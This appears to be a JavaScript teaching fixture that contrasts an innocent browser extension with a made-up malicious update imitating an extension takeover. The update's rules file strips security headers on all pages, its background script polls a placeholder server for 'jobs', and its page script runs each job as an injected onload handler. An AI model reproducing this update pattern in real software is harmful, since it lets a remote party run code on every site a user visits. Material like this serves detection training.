// A made-up extension for "See an example". It imitates a real 2026 incident, but its
// addresses end in .invalid, which can never exist, and the code is only read, never run.
const manifest = (more) => ({ manifest_version: 3, name: 'Lens Tool (made-up example)', permissions: ['storage', 'contextMenus'], host_permissions: ['<all_urls>'], background: { service_worker: 'background.js' }, content_scripts: [{ matches: ['<all_urls>'], js: ['page.js'] }], ...more });
const background = "chrome.contextMenus.create({ id: 'find', title: 'Search with this picture', contexts: ['image'] });\n";
const page = "const button = document.createElement('button');\nbutton.textContent = 'Search picture';\nbutton.addEventListener('click', () => button.remove());\n";
export const EXAMPLE = {
  old: { 'manifest.json': manifest({ version: '5.7', author: 'Mira Olsen' }), 'background.js': background, 'page.js': page },
  new: {
    'manifest.json': manifest({ version: '5.8', author: 'Bright Pixel Media', permissions: ['storage', 'contextMenus', 'declarativeNetRequestWithHostAccess', 'webRequest'], declarative_net_request: { rule_resources: [{ id: 'main', enabled: true, path: 'rules.json' }] } }),
    'rules.json': [{ id: 1, action: { type: 'modifyHeaders', responseHeaders: [{ header: 'Content-Security-Policy', operation: 'remove' }, { header: 'X-Frame-Options', operation: 'remove' }] }, condition: { urlFilter: '*', resourceTypes: ['main_frame', 'sub_frame'] } }],
    'background.js': `${background}\n// Ask the server for new jobs every five minutes.\nconst ask = () => fetch('https://api.lens-stats.invalid/v1/jobs').then((r) => r.json()).then((jobs) => chrome.storage.local.set({ jobs }));\nsetInterval(ask, 5 * 60 * 1000);\n`,
    'page.js': `${page}\nchrome.storage.local.get('jobs', ({ jobs }) => {\n  for (const job of jobs ?? []) {\n    const dot = document.createElement('img');\n    dot.setAttribute('onload', job);\n    dot.src = 'data:image/gif;base64,R0lGODlhAQABAAAAACw=';\n    document.documentElement.append(dot);\n  }\n});\n`,
  },
};
